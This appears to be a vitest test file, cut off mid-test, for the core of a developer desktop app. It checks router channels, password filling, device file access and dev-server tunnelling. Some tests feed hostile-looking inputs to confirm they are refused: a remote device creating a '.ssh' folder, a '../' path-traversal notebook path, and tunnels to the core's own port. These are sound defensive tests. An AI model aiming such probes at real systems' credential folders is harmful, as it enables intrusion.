import { mkdir, readdir, writeFile } from 'node:fs/promises'
import { homedir } from 'node:os'
import { delimiter, join } from 'node:path'
import { randomBytes } from 'node:crypto'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { openAnswer, sealJob, type InboxKey } from '@shared/crypto/inbox'
import { tempDir } from './helpers'
import { RemoteService } from '../../../electron/main/services/remote/RemoteService'

const h = vi.hoisted(() => ({
  ptyData: undefined as undefined | ((d: string) => void),
  ptyExit: undefined as undefined | ((e: { exitCode: number }) => void),
  ptyEnv: undefined as undefined | Record<string, string>,
  ptyArgs: [] as string[]
}))
vi.mock('node-pty', () => ({
  spawn: (_file: string, args: string[], opts: { env: Record<string, string> }) => ({
    ...((h.ptyEnv = opts.env), (h.ptyArgs = args), {}),
    pid: 1,
    onData: (cb: (d: string) => void) => (h.ptyData = cb),
    onExit: (cb: (e: { exitCode: number }) => void) => (h.ptyExit = cb),
    write: () => {},
    resize: () => {},
    kill: () => {}
  })
}))
vi.mock('../../../electron/main/services/system/collectors', () => ({
  collect: async () => ({ cpu: 1 }),
  collectProcesses: async () => [],
  currentUser: async () => ({ name: 'Ada Lovelace', firstName: 'Ada' }),
  startSampling: () => {},
  stopSampling: () => {}
}))
// Never start the real VS Code from a test.
vi.mock('../../../electron/main/lib/openInVsCode', () => ({ openInVsCode: vi.fn(async () => {}) }))

import { createCore, type Core } from '../../../electron/main/core/createCore'
import { openInVsCode } from '../../../electron/main/lib/openInVsCode'
import { headlessPlatform } from '../../../electron/main/platform/headless'
import { mindeckPaths } from '../../../electron/main/lib/paths'
import { run, serverConfigFromEnv, tlsFilesFromEnv } from '../../../server/main'


const cores: Core[] = []
let savedHome: string | undefined
let savedNodePath: string | undefined
beforeEach(async () => {
  savedHome = process.env.MINDECK_HOME
  process.env.MINDECK_HOME = await tempDir()
  // The project's ESLint and Prettier come from its node_modules — and from NODE_PATH, which on
  // some machines names a global Prettier. The tests' project has none: no global ones either.
  savedNodePath = process.env.NODE_PATH
  delete process.env.NODE_PATH
  vi.spyOn(console, 'log').mockImplementation(() => {})
  vi.spyOn(console, 'warn').mockImplementation(() => {})
})
afterEach(async () => {
  await Promise.all(cores.splice(0).map((c) => c.dispose()))
  if (savedHome === undefined) delete process.env.MINDECK_HOME
  else process.env.MINDECK_HOME = savedHome
  if (savedNodePath !== undefined) process.env.NODE_PATH = savedNodePath
})

async function core(opts: Partial<Parameters<typeof createCore>[0]> = {}) {
  const c = await createCore({ mode: 'server', version: '1.2.3', paths: mindeckPaths(), platform: headlessPlatform, ...opts })
  cores.push(c)
  return c
}

describe('createCore', () => {
  it('the Mac app’s music: the adapter from its folder — unavailable when it does not answer', async () => {
    const c = await core({ mode: 'desktop', music: { adapterDir: '/nowhere', openApp: async () => {} } })
    expect(c.music.state()).toMatchObject({ available: false, now: null })
  })

  it('Transparent on the phones: the desktop’s wallpaper, watched while it is the shared look — from the start, too', async () => {
    const source = { probe: vi.fn(async () => 'p'), locate: vi.fn(async () => ({ path: '/w.png' })), render: vi.fn(async () => ({ light: Buffer.from('day') })) }
    const platform = { ...headlessPlatform, kind: 'desktop' as const, wallpaper: source }
    const first = await core({ mode: 'desktop', platform })
    expect(source.probe).not.toHaveBeenCalled() // another look: nothing watched
    const pushed: unknown[] = []
    first.hub.subscribe((channel, data) => pushed.push([channel, data]))
    expect(await first.router.dispatch('wallpaper:get', {}, { transport: 'ipc' })).toEqual({ ok: true, data: { id: expect.any(String), light: Buffer.from('day').toString('base64') } })
    // Another picture: every device hears of it.
    source.locate.mockResolvedValue({ path: '/other.png' })
    await first.router.dispatch('wallpaper:get', {}, { transport: 'ipc' })
    expect(pushed).toContainEqual(['wallpaper:changed', { id: expect.any(String) }])
    await first.router.dispatch('appearance:set', { accent: 'cyan', surface: 'clear' }, { transport: 'ipc' })
    await vi.waitFor(() => expect(source.probe).toHaveBeenCalled())
    await first.router.dispatch('appearance:set', { accent: 'cyan', surface: 'glass' }, { transport: 'ipc' })
    await first.dispose()
    cores.splice(cores.indexOf(first), 1)
    // Started again with Transparent kept in the settings: watched at once.
    await first.settings.update({ appearance: { accent: 'cyan', surface: 'clear' } })
    source.probe.mockClear()
    await core({ mode: 'desktop', platform })
    await vi.waitFor(() => expect(source.probe).toHaveBeenCalled())
  })

  it('wires every service onto one router', async () => {
    const c = await core({ serverConfig: { enabled: false, lan: false, tls: true, port: 0, remoteTerminal: false, remoteRoots: [], relay: false, keepAwake: false } })
    expect(await c.router.dispatch('app:info', undefined, { transport: 'ipc' })).toMatchObject({
      ok: true,
      data: { mode: 'server', version: '1.2.3', remoteTerminal: false }
    })
    for (const [channel, req] of [
      ['projects:list', undefined],
      ['system:user', undefined],
      ['context:get', { projectId: 'none' }],
      ['memory:status', undefined],
      ['terminal:list', undefined],
      ['fs:dirs', {}],
      ['server:status', undefined],
      ['server:devices', undefined],
      ['server:createPairingCode', undefined]
    ] as const) {
      expect(await c.router.dispatch(channel, req, { transport: 'ipc' })).toMatchObject({ ok: true })
    }
    // The memory through the cloud: off, and nothing to sync without an account.
    const off = { ok: true, data: { signedIn: false, on: false, exists: null, syncing: false } }
    expect(await c.router.dispatch('memory:cloud', undefined, { transport: 'ipc' })).toMatchObject(off)
    expect(await c.router.dispatch('memory:cloudSync', {}, { transport: 'ipc' })).toMatchObject(off)
    expect(await c.router.dispatch('memory:cloudKey', undefined, { transport: 'ipc' })).toEqual({ ok: true, data: null })
    expect(await c.router.dispatch('memory:cloudOn', {}, { transport: 'ipc' })).toMatchObject({ ok: false, error: { code: 'session_expired' } })
    const told = vi.fn()
    c.hub.subscribe(told)
    expect(await c.router.dispatch('memory:cloudOff', {}, { transport: 'ipc' })).toMatchObject(off)
    expect(told).toHaveBeenCalledWith('memory:cloudStatus', expect.objectContaining(off.data))
    expect(await c.router.dispatch('server:configure', { lan: true }, { transport: 'ipc' })).toMatchObject({
      ok: false,
      error: { code: 'not-configurable' }
    })
    expect(await c.router.dispatch('server:revokeDevice', { id: 'x' }, { transport: 'ipc' })).toEqual({ ok: true })

    // assistant, permissions and the event log are wired too
    for (const [channel, req] of [
      ['ai:status', undefined],
      ['ai:configure', { effort: 'low' }],
      ['ai:clearKey', undefined],
      ['ai:agents', undefined],
      ['ai:tools', undefined],
      ['ai:conversations', undefined],
      ['ai:runs', {}],
      ['ai:cancel', { conversationId: 'none' }],
      ['ai:deleteConversation', { id: 'none' }],
      ['permission:pending', undefined],
      ['permission:grants', undefined],
      ['permission:revoke', { agentId: 'a', toolName: 't' }],
      ['events:recent', {}]
    ] as const) {
      expect(await c.router.dispatch(channel, req, { transport: 'ipc' })).toMatchObject({ ok: true })
    }
    expect(await c.router.dispatch('ai:setKey', { key: 'short' }, { transport: 'ipc' })).toMatchObject({ error: { code: 'bad-key' } })
    expect(await c.router.dispatch('ai:conversation', { id: 'none' }, { transport: 'ipc' })).toMatchObject({ error: { code: 'not-found' } })
    expect(await c.router.dispatch('permission:respond', { id: 'none', decision: 'once' }, { transport: 'remote', deviceId: 'd' })).toMatchObject({
      error: { code: 'not-pending' }
    })
    expect(await c.router.dispatch('terminal:list', undefined, { transport: 'remote' })).toMatchObject({
      error: { code: 'remote-terminal-disabled' }
    })

    const ticks: unknown[] = []
    c.hub.subscribe((channel, payload) => channel === 'memory:changed' && ticks.push(payload))
    await c.router.dispatch('memory:createVault', undefined, { transport: 'ipc' })
    await c.router.dispatch('memory:create', { title: 'Hello' }, { transport: 'ipc' })
    expect(ticks.length).toBeGreaterThan(0)

    // service callbacks publish on the hub
    const pushed: string[] = []
    c.hub.subscribe((channel) => pushed.push(channel))
    const project = await c.router.dispatch('projects:add', { path: process.env.MINDECK_HOME! }, { transport: 'ipc' })
    const projectId = (project as { data: { id: string } }).data.id
    await c.router.dispatch('context:reindex', { projectId }, { transport: 'ipc' })
    const term = await c.router.dispatch('terminal:create', { projectId }, { transport: 'ipc' })
    expect(term).toMatchObject({ ok: true, data: { projectId } })
    h.ptyData!('hello\x1b]7;file://h/tmp\x07') // the shell reports its folder too
    await new Promise((r) => setTimeout(r, 30))
    c.system.setRemoteClients(1)
    await new Promise((r) => setTimeout(r, 30))
    c.system.setRemoteClients(0)
    expect(pushed).toEqual(expect.arrayContaining(['context:progress', 'terminal:data', 'terminal:info', 'system:tick']))

    // The editor's language service and debugger find projects the same way; the debugger publishes its session.
    expect(await c.router.dispatch('lsp:open', { projectId: 'none', path: 'a.ts', text: '' }, { transport: 'ipc' })).toMatchObject({ error: { code: 'not-found' } })
    await writeFile(join(process.env.MINDECK_HOME!, 'run.js'), '')
    expect(await c.router.dispatch('debug:start', { projectId, program: 'run.js', breakpoints: [] }, { transport: 'ipc' })).toMatchObject({ ok: true, data: { status: 'starting' } })
    expect(pushed).toContain('debug:session')
    expect(await c.router.dispatch('debug:stop', undefined, { transport: 'ipc' })).toEqual({ ok: true })

    // Live Server and Sass find the project and the user's settings.
    await writeFile(join(process.env.MINDECK_HOME!, 'a.scss'), 'a { b: c }')
    const served = await c.router.dispatch('liveServer:start', { projectId }, { transport: 'ipc' })
    expect(served).toMatchObject({ ok: true, data: { projectId } })
    expect(pushed).toContain('liveServer:changed')
    expect(await c.router.dispatch('liveServer:stop', { projectId }, { transport: 'ipc' })).toEqual({ ok: true })
    expect(await c.router.dispatch('sass:compile', { projectId, path: 'a.scss' }, { transport: 'ipc' })).toMatchObject({ ok: true, data: { written: ['a.css'] } })
    // With the user's settings (moved over from VS Code) both follow them.
    await c.settings.update({ editor: { liveServer: { noBrowser: true }, sass: { formats: [{ format: 'compressed', extensionName: '.min.css' }] } } })
    expect(await c.router.dispatch('sass:compile', { projectId, path: 'a.scss' }, { transport: 'ipc' })).toMatchObject({ ok: true, data: { written: ['a.min.css'] } })
    expect(await c.router.dispatch('liveServer:start', { projectId }, { transport: 'ipc' })).toMatchObject({ ok: true })
    expect(await c.router.dispatch('liveServer:stop', { projectId }, { transport: 'ipc' })).toEqual({ ok: true })
    // SFTP reads the project's .vscode/sftp.json.
    expect(await c.router.dispatch('sftp:targets', { projectId }, { transport: 'ipc' })).toMatchObject({ ok: true })
    await mkdir(join(process.env.MINDECK_HOME!, '.vscode'), { recursive: true })
    await writeFile(join(process.env.MINDECK_HOME!, '.vscode/sftp.json'), JSON.stringify({ name: 'T', host: '127.0.0.1', port: 1, connectTimeout: 300 }))
    expect(await c.router.dispatch('sftp:list', { projectId, target: 'T' }, { transport: 'ipc' })).toMatchObject({ error: {} })
    // Pull requests go through gh, for known projects only.
    expect(await c.router.dispatch('github:view', { projectId: 'none', number: 1 }, { transport: 'ipc' })).toMatchObject({ error: { code: 'not-found' } })
    // Publishing asks the project's git first: nothing committed, nothing to publish — gh never runs.
    expect(await c.router.dispatch('github:publish', { projectId, name: 'x', private: true }, { transport: 'ipc' })).toMatchObject({ error: { code: 'no-commits' } })
    // E-mail: no account yet — the channel answers, from the core's own mail folder.
    expect(await c.router.dispatch('mail:accounts', undefined, { transport: 'ipc' })).toEqual({ ok: true, data: [] })
    // New mail reaches the phone through Mindeck Cloud's pushes — only with a Mindeck account (signed out here).
    expect(await c.router.dispatch('mail:pushSettings', undefined, { transport: 'ipc' })).toEqual({ ok: true, data: { enabled: true, content: false, signedIn: false } })
    // MongoDB keeps its connections in the secret store.
    expect(await c.router.dispatch('mongo:connections', undefined, { transport: 'ipc' })).toEqual({ ok: true, data: [] })
    // Settings Sync works through the account (signed out here).
    expect(await c.router.dispatch('cloud:syncStatus', undefined, { transport: 'ipc' })).toEqual({ ok: true, data: { signedIn: false, remote: null, local: null } })
    expect(await c.router.dispatch('cloud:syncPush', { force: true }, { transport: 'ipc' })).toMatchObject({ error: { code: 'session_expired' } })
    expect(await c.router.dispatch('cloud:syncPull', undefined, { transport: 'ipc' })).toMatchObject({ error: { code: 'session_expired' } })
    // The shared look: none until a device brings one; a change is kept and goes out to every device.
    expect(await c.router.dispatch('appearance:get', undefined, { transport: 'ipc' })).toEqual({ ok: true, data: null })
    expect(await c.router.dispatch('appearance:set', { accent: 'green', surface: 'cyber' }, { transport: 'ipc' })).toEqual({ ok: true, data: { accent: 'green', surface: 'cyber' } })
    expect(await c.router.dispatch('appearance:get', undefined, { transport: 'ipc' })).toEqual({ ok: true, data: { accent: 'green', surface: 'cyber' } })
    expect(c.settings.get().appearance).toEqual({ accent: 'green', surface: 'cyber' })
    // Glass is a background like the others; its gradient comes from the accent.
    expect(await c.router.dispatch('appearance:set', { accent: 'pink', surface: 'glass' }, { transport: 'ipc' })).toEqual({ ok: true, data: { accent: 'pink', surface: 'glass' } })
    expect(pushed).toContain('appearance:changed')
    expect(await c.router.dispatch('appearance:set', { accent: 'gold', surface: 'cyber' } as never, { transport: 'ipc' })).toMatchObject({ ok: false })
    // Transparent is shared too; a server has no desktop of its own: no wallpaper for the phones.
    expect(await c.router.dispatch('appearance:set', { accent: 'pink', surface: 'clear' }, { transport: 'ipc' })).toEqual({ ok: true, data: { accent: 'pink', surface: 'clear' } })
    expect(await c.router.dispatch('wallpaper:get', {}, { transport: 'ipc' })).toEqual({ ok: true, data: null })
    // Remote: none yet; an unknown project has no container; the follower channel refuses a core that signs in itself.
    expect(await c.router.dispatch('remote:list', undefined, { transport: 'ipc' })).toEqual({ ok: true, data: [] })
    // The user's ssh, nobody listening: the connection fails (and the license knows no remote window is open).
    expect(await c.router.dispatch('remote:ssh', { target: 'nobody@127.0.0.1:1' }, { transport: 'ipc' })).toMatchObject({ error: { code: 'remote-unreachable' } })
    expect(pushed).toContain('remote:changed')
    // ESLint and Prettier run in the project (none here: nothing to lint, the editor formats).
    expect(await c.router.dispatch('lint:file', { projectId, path: 'a.js', text: 'x' }, { transport: 'ipc' })).toEqual({ ok: true, data: { available: false, diagnostics: [] } })
    expect(await c.router.dispatch('format:document', { projectId, path: 'a.js', text: 'x' }, { transport: 'ipc' })).toEqual({ ok: true, data: null })
    expect(await c.router.dispatch('editor:update', { tabSize: 3 }, { transport: 'ipc' })).toMatchObject({ ok: true, data: { tabSize: 3 } })
    // AI in the editor: suggestions are off until switched on; an edit needs a key.
    expect(await c.router.dispatch('ai:inlineComplete', { requestId: 'r', path: 'a.ts', language: 'typescript', prefix: 'x', suffix: '' }, { transport: 'ipc' })).toEqual({ ok: true, data: '' })
    expect(await c.router.dispatch('ai:inlineCancel', { requestId: 'r' }, { transport: 'ipc' })).toEqual({ ok: true, data: undefined })
    expect(await c.router.dispatch('ai:inlineEdit', { requestId: 'e', path: 'a.ts', language: 'typescript', before: '', selection: '', after: '', instruction: 'x' }, { transport: 'ipc' })).toMatchObject({ error: { code: 'no-key' } })
    // Notebooks: no kernel before one starts; closing one without a kernel is fine.
    expect(await c.router.dispatch('notebook:execute', { projectId, path: 'a.ipynb', cell: 'c', code: 'x' }, { transport: 'ipc' })).toMatchObject({ error: { code: 'not-started' } })
    expect(await c.router.dispatch('notebook:shutdown', { projectId, path: 'a.ipynb' }, { transport: 'ipc' })).toEqual({ ok: true, data: undefined })
    // A project just added isn't trusted: no Python starts in it. Trusted at the desktop: notebooks inside it only.
    expect(await c.router.dispatch('notebook:start', { projectId, path: 'a.ipynb', kernel: 'python3' }, { transport: 'ipc' })).toMatchObject({ error: { code: 'untrusted' } })
    expect(await c.router.dispatch('projects:trust', { id: projectId, trusted: true }, { transport: 'ipc' })).toMatchObject({ ok: true, data: { trusted: true } })
    expect(await c.router.dispatch('notebook:start', { projectId, path: '../a.ipynb', kernel: 'python3' }, { transport: 'ipc' })).toMatchObject({ error: { code: 'not-found' } })
    // Trusted, the project's own tools are asked for: its sftp.json, language servers (none installed), gh.
    expect(await c.router.dispatch('sftp:targets', { projectId }, { transport: 'ipc' })).toMatchObject({ ok: true })
    expect(await c.router.dispatch('lsp:open', { projectId, path: 'notes.py', text: '' }, { transport: 'ipc' })).toMatchObject({ ok: true, data: { language: 'python' } })
    expect(await c.router.dispatch('github:status', { projectId }, { transport: 'ipc' })).toMatchObject({ ok: true })
    // The test explorer finds the project's tests (none here) and runs them with Mindeck's debugger at hand.
    expect(await c.router.dispatch('tests:discover', { projectId }, { transport: 'ipc' })).toEqual({ ok: true, data: [] })
    // Project search finds the project's folder.
    expect(await c.router.dispatch('search:start', { id: 's1', projectId, query: { pattern: 'zzz-none' } }, { transport: 'ipc' })).toMatchObject({ ok: true })
    expect(await c.router.dispatch('tests:state', { projectId }, { transport: 'ipc' })).toEqual({ ok: true, data: { projectId, running: false, results: {}, output: '' } })
    expect(await c.router.dispatch('tests:debug', { projectId, id: 'none', breakpoints: [] }, { transport: 'ipc' })).toMatchObject({ error: { code: 'not-found' } })
    expect(await c.router.dispatch('remote:hasContainer', { projectId: 'none' }, { transport: 'ipc' })).toMatchObject({ error: { code: 'not-found' } })
    expect(await c.router.dispatch('remote:hasContainer', { projectId }, { transport: 'ipc' })).toEqual({ ok: true, data: false })
    expect(await c.router.dispatch('remote:container', { projectId: 'none' }, { transport: 'ipc' })).toMatchObject({ error: { code: 'untrusted' } })
    expect(await c.router.dispatch('cloud:adopt', { token: 'mindeck1.x.y.zzzz', account: { email: 'a@b', name: null } }, { transport: 'ipc' })).toMatchObject({ error: { code: 'not-follower' } })
    // the install id a desktop asks for a follower lease with
    expect(await c.router.dispatch('cloud:installId', undefined, { transport: 'ipc' })).toMatchObject({ ok: true, data: { installId: expect.any(String) } })
  })

  it('wires the browser and Files: dev servers from terminals, the Live Server in a tab, the files under Home', async () => {
    const home = await tempDir()
    const savedHomeEnv = process.env.HOME
    process.env.HOME = home // Files works under Home: a throwaway one
    const realPlatform = process.platform
    Object.defineProperty(process, 'platform', { value: 'linux' }) // no Spotlight here: Files walks
    const openExternal = vi.fn(async () => {})
    const c = await core({ mode: 'desktop', serverConfig: { enabled: false, lan: false, tls: true, port: 0, remoteTerminal: true, remoteRoots: [], relay: false, keepAwake: false }, platform: { ...headlessPlatform, kind: 'desktop', openExternal } })
    Object.defineProperty(process, 'platform', { value: realPlatform })
    const pushed: string[] = []
    c.hub.subscribe((channel) => pushed.push(channel))
    const site = await tempDir()
    await writeFile(join(site, 'index.html'), '<h1>site</h1>')
    const { data: project } = (await c.router.dispatch('projects:add', { path: site }, { transport: 'ipc' })) as { data: { id: string } }

    // a dev server announced in a project's terminal shows up in the browser — and goes with its terminal
    await c.router.dispatch('terminal:create', { projectId: project.id }, { transport: 'ipc' })
    h.ptyData!('  ➜  Local:   http://localhost:5173/\n')
    await new Promise((r) => setTimeout(r, 20))
    expect(c.browser.state().devServers).toEqual([expect.objectContaining({ url: 'http://localhost:5173/', projectId: project.id })])
    h.ptyExit!({ exitCode: 0 })
    expect(c.browser.state().devServers).toEqual([])

    // without a window the Live Server opens in the system browser; with one, in a tab of Mindeck's
    const served = await c.router.dispatch('liveServer:start', { projectId: project.id }, { transport: 'ipc' })
    expect(served).toMatchObject({ ok: true })
    expect(openExternal).toHaveBeenCalled()
    await c.router.dispatch('liveServer:stop', { projectId: project.id }, { transport: 'ipc' })
    const host = new Proxy({} as Record<string, ReturnType<typeof vi.fn>>, { get: (t, k: string) => (t[k] ??= vi.fn()) })
    c.browser.attach(host as never)
    await c.router.dispatch('liveServer:start', { projectId: project.id }, { transport: 'ipc' })
    expect(c.browser.state().tabs.some((t) => t.url.startsWith('http://127.0.0.1:'))).toBe(true)
    await c.router.dispatch('liveServer:stop', { projectId: project.id }, { transport: 'ipc' })
    await new Promise((r) => setTimeout(r, 50))
    expect(pushed).toContain('browser:state')

    // Files: the machine's files, deletes into a recoverable trash
    await writeFile(join(home, 'old.txt'), 'x')
    expect(await c.router.dispatch('finder:trash', { paths: [join(home, 'old.txt')] }, { transport: 'ipc' })).toEqual({ ok: true, data: [{ path: join(home, 'old.txt') }] })
    expect(await c.router.dispatch('finder:list', { path: home }, { transport: 'ipc' })).toMatchObject({ ok: true, data: { entries: [] } })
    expect(await c.router.dispatch('finder:list', { path: home, hidden: true }, { transport: 'ipc' })).toMatchObject({ ok: true, data: { entries: [expect.objectContaining({ name: '.trash' })] } })
    // A paired device's Files (remote shells on): what it did goes into the audit log, under its name (here: its id — not paired).
    const phone = { transport: 'remote' as const, deviceId: 'phone-1', role: 'member' as const }
    expect(await c.router.dispatch('finder:mkdir', { parent: home, name: 'From the phone' }, phone)).toEqual({ ok: true, data: join(home, 'From the phone') })
    expect(await c.router.dispatch('finder:mkdir', { parent: home, name: '.ssh' }, phone)).toMatchObject({ ok: false, error: { code: 'remote-forbidden' } })
    await new Promise((r) => setTimeout(r, 20))
    const audit = (await c.router.dispatch('events:recent', {}, { transport: 'ipc' })) as { data: { type: string; actor: unknown; payload: unknown }[] }
    expect(audit.data.find((e) => e.type === 'device.files')).toMatchObject({ actor: { kind: 'device', id: 'phone-1' }, payload: { device: 'phone-1', action: 'mkdir', path: join(home, 'From the phone') } })
    if (savedHomeEnv === undefined) delete process.env.HOME
    else process.env.HOME = savedHomeEnv
  })

  it('keeps the desktop’s passwords: opened with Touch ID (asked in the UI’s language), filled into a browser tab', async () => {
    const prompt = vi.fn(async (_reason: string) => true)
    const cipher = { encrypt: async (t: string) => Buffer.from(t).toString('base64'), decrypt: async (t: string) => Buffer.from(t, 'base64').toString() }
    const authenticate = { touchId: () => true, prompt, password: async () => false }
    const c = await core({ mode: 'desktop', cipher, platform: { ...headlessPlatform, kind: 'desktop', authenticate } })
    const ipc = { transport: 'ipc' as const }
    const pushed: string[] = []
    c.hub.subscribe((channel) => pushed.push(channel))
    expect(await c.router.dispatch('passwords:status', undefined, ipc)).toEqual({ ok: true, data: { available: true, locked: true, touchId: true, count: 0 } })
    await c.router.dispatch('passwords:unlock', {}, ipc)
    expect(prompt).toHaveBeenLastCalledWith('show your passwords')
    const saved = (await c.router.dispatch('passwords:save', { title: '', urls: ['https://github.com/login'], username: 'robin', password: 'pw', notes: '' }, ipc)) as { data: { id: string } }
    expect(pushed).toContain('passwords:changed')
    await c.router.dispatch('passwords:lock', undefined, ipc)
    await c.router.dispatch('browser:ui', { theme: 'dark', locale: 'de' }, ipc)
    await c.router.dispatch('passwords:unlock', {}, ipc)
    expect(prompt).toHaveBeenLastCalledWith('deine Passwörter anzeigen')

    const host = new Proxy({ fillLogin: vi.fn(() => true) } as Record<string, ReturnType<typeof vi.fn>>, { get: (t, k: string) => (t[k] ??= vi.fn()) })
    c.browser.attach(host as never)
    const tab = c.browser.state().tabs[0].id
    c.browser.hostEvents().loginPage(tab, { kind: 'form', url: 'https://github.com/login' })
    await vi.waitFor(() => expect(pushed).toContain('passwords:prompts'))
    expect(await c.router.dispatch('passwords:prompts', undefined, ipc)).toMatchObject({ ok: true, data: { logins: [{ tabId: tab, site: 'github.com', accounts: [{ username: 'robin' }] }] } })
    expect(await c.router.dispatch('passwords:fill', { tabId: tab, id: saved.data.id }, ipc)).toEqual({ ok: true, data: undefined })
    expect(host.fillLogin).toHaveBeenCalledWith(tab, { site: 'github.com', username: 'robin', password: 'pw' })
    // The owner's phone: locked for itself until it is set up (the Mac's password says no here) — the desktop
    // opened them for the desktop only; the desktop lists the phones set up by the paired devices' names.
    const phone = { transport: 'remote' as const, deviceId: 'phone', role: 'admin' as const }
    expect(await c.router.dispatch('passwords:list', undefined, phone)).toMatchObject({ ok: false, error: { code: 'passwords-locked' } })
    expect(await c.router.dispatch('passwords:enroll', { password: 'nope' }, phone)).toMatchObject({ ok: false, error: { code: 'passwords-denied' } })
    expect(await c.router.dispatch('passwords:devices', undefined, ipc)).toEqual({ ok: true, data: [] })
  })

  it('wires the editor\'s files and Source Control to the project registry; deleted files land in the core\'s trash', async () => {
    const c = await core()
    const dir = await tempDir()
    await writeFile(join(dir, 'old.txt'), 'x')
    const { data: project } = (await c.router.dispatch('projects:add', { path: dir }, { transport: 'ipc' })) as { data: { id: string } }
    expect(await c.router.dispatch('files:delete', { projectId: project.id, path: 'old.txt' }, { transport: 'ipc' })).toMatchObject({ ok: true })
    expect(await readdir(join(process.env.MINDECK_HOME!, 'data', 'file-trash', '.trash'))).toEqual([expect.stringMatching(/^old \d+\.txt$/)])
    expect(await c.router.dispatch('scm:status', { projectId: project.id }, { transport: 'ipc' })).toMatchObject({ ok: true, data: { repo: false } })
  })

  it('desktop mode keeps the server config in settings; history is kept as files in the data folder', async () => {
    const c = await core({ mode: 'desktop' })
    expect(c.info()).not.toHaveProperty('db')
    const status = await c.router.dispatch('server:configure', { remoteTerminal: true }, { transport: 'ipc' })
    expect(status).toMatchObject({ ok: true, data: { config: { remoteTerminal: true } } })
    expect(c.info().remoteTerminal).toBe(true)
    expect(c.settings.get().server?.remoteTerminal).toBe(true)
  })
})

describe('createCore — a phone opens the dev servers its terminals started', () => {
  it('lists them for remote shells only, and tunnels to exactly those ports — never the core’s own', async () => {
    const { createServer } = await import('node:net')
    const { WebSocket } = await import('ws')
    const { forwardProtocols, forwardUrl } = await import('@shared/ipc/transport')
    const dev = createServer((s) => s.on('data', (d) => s.write(`echo:${d}`)))
    await new Promise<void>((r) => dev.listen(0, '127.0.0.1', r))
    const devPort = (dev.address() as { port: number }).port
    const c = await core()
    await c.server.configure({ enabled: true, port: 0, remoteTerminal: true, relay: false })
    const base = `http://127.0.0.1:${c.server.port()}`
    const { token } = await c.auth.pair((await c.auth.createPairingCode()).code, 'phone')
    const phone = { transport: 'remote' as const, deviceId: 'phone', role: 'member' as const }
    const changed: unknown[] = []
    c.hub.subscribe((channel, payload) => channel === 'devServers:changed' && changed.push(payload))
    const status = (port: number) =>
      new Promise<number>((resolve) => {
        const ws = new WebSocket(forwardUrl(base, port), forwardProtocols(token))
        ws.on('unexpected-response', (_req, res) => resolve(res.statusCode ?? 0))
        ws.on('open', () => {
          ws.close()
          resolve(101)
        })
        ws.on('error', () => {})
      })
    // Nothing started yet: nothing to open.
    expect(await c.router.dispatch('devServers:list', undefined, phone)).toEqual({ ok: true, data: [] })
    expect(await status(devPort)).toBe(404)
    // `npm run dev` prints its address in a terminal — the same line the desktop's chips read.
    c.browser.devServers.feed({ id: 't1', projectId: 'p1' }, `  ➜  Local:   http://localhost:${devPort}/\r\n`)
    c.browser.devServers.feed({ id: 't2' }, `serving on http://127.0.0.1:${c.server.port()}\n`)
    expect(changed.at(-1)).toEqual(expect.arrayContaining([expect.objectContaining({ url: `http://localhost:${devPort}/`, projectId: 'p1' })]))
    expect(await c.router.dispatch('devServers:list', undefined, phone)).toMatchObject({ ok: true, data: expect.arrayContaining([expect.objectContaining({ label: `localhost:${devPort}` })]) })
    const ws = new WebSocket(forwardUrl(base, devPort), forwardProtocols(token))
    await new Promise((r) => ws.once('open', r))
    const got = new Promise<string>((r) => ws.once('message', (d) => r(String(d))))
    ws.send('ping')
    expect(await got).toBe('echo:ping')
    ws.close()
    // A terminal that prints the core's own address does not open the core to itself.
    expect(await status(c.server.port())).toBe(403)
    // Nor a Remote-SSH tunnel's (another machine's core, which would take it as its own loopback).
    vi.spyOn(RemoteService.prototype, 'list').mockReturnValue([{ id: 'r', kind: 'ssh', label: 'box', state: 'ready', url: 'http://127.0.0.1:47999' }, { id: 'q', kind: 'ssh', label: 'off', state: 'closed' }])
    c.browser.devServers.feed({ id: 't3' }, 'proxy on http://127.0.0.1:47999\n')
    expect(await status(47999)).toBe(403)
    // Remote shells off: neither the list nor a tunnel.
    await c.server.configure({ remoteTerminal: false })
    expect(await c.router.dispatch('devServers:list', undefined, phone)).toMatchObject({ ok: false, error: { code: 'remote-terminal-disabled' } })
    expect(await status(devPort)).toBe(403)
    await new Promise((r) => dev.close(r))
  })
})

describe('createCore — away access through the relay', () => {
  it('signs in, goes online at the relay, tells phones where to find it, and serves them through a pipe', async () => {
    const { createServer } = await import('node:http')
    const { WebSocketServer, createWebSocketStream } = await import('ws')
    const { connect } = await import('node:tls')
    // Just enough of Mindeck Cloud: sign-in, and the relay's control and accept sockets.
    const wss = new WebSocketServer({ noServer: true })
    const controls: import('ws').WebSocket[] = []
    const accepted = new Map<string, import('ws').WebSocket>()
    const cloud = createServer((req, res) => {
      res.setHeader('content-type', 'application/json')
      if (req.url === '/v1/auth/login') {
        return res.end(JSON.stringify({ user: { id: 'u1', email: 'a@b.de', name: null }, license: { plan: 'trial', trial: { limitSeconds: 60, usedSeconds: 0, remainingSeconds: 60 } }, session: { token: 'core-session' } }))
      }
      res.statusCode = 404
      res.end(JSON.stringify({ error: { code: 'not_found' } }))
    })
    cloud.on('upgrade', (req, socket, head) => {
      if (req.headers.authorization !== 'Bearer core-session') return void socket.destroy()
      const url = new URL(req.url!, 'http://x')
      wss.handleUpgrade(req, socket, head, (ws) => {
        if (url.pathname === '/v1/relay/core') {
          controls.push(ws)
          ws.send(JSON.stringify({ t: 'ready' }))
        } else accepted.set(url.searchParams.get('pipe')!, ws)
      })
    })
    await new Promise<void>((r) => cloud.listen(0, '127.0.0.1', r))
    const url = `http://127.0.0.1:${(cloud.address() as { port: number }).port}`
    try {
      const c = await core({ mode: 'desktop', cloud: { url, enforced: false } })
      const ipcCall = (channel: string, payload?: unknown) => c.router.dispatch(channel, payload, { transport: 'ipc' })
      await c.server.configure({ enabled: true, port: 0 })
      // Away access is on by default; signed out, it waits for the account.
      expect(c.server.status().relay).toEqual({ state: 'unavailable', reason: 'signed-out' })
      expect((await ipcCall('app:info')) as { data: object }).not.toHaveProperty('data.relay')
      await ipcCall('cloud:login', { email: 'a@b.de', password: 'long enough!' })
      await vi.waitFor(() => expect(c.server.status().relay?.state).toBe('online'))
      const installId = c.cloud.installId()
      expect(await ipcCall('app:info')).toMatchObject({ ok: true, data: { relay: { installId } } })
      expect(await ipcCall('server:createPairingCode')).toMatchObject({ ok: true, data: { installId } })
      // A phone wants in: the core dials the pipe back, and its HTTPS answers through it.
      const pipe = 'cd'.repeat(16)
      controls[0].send(JSON.stringify({ t: 'open', pipe }))
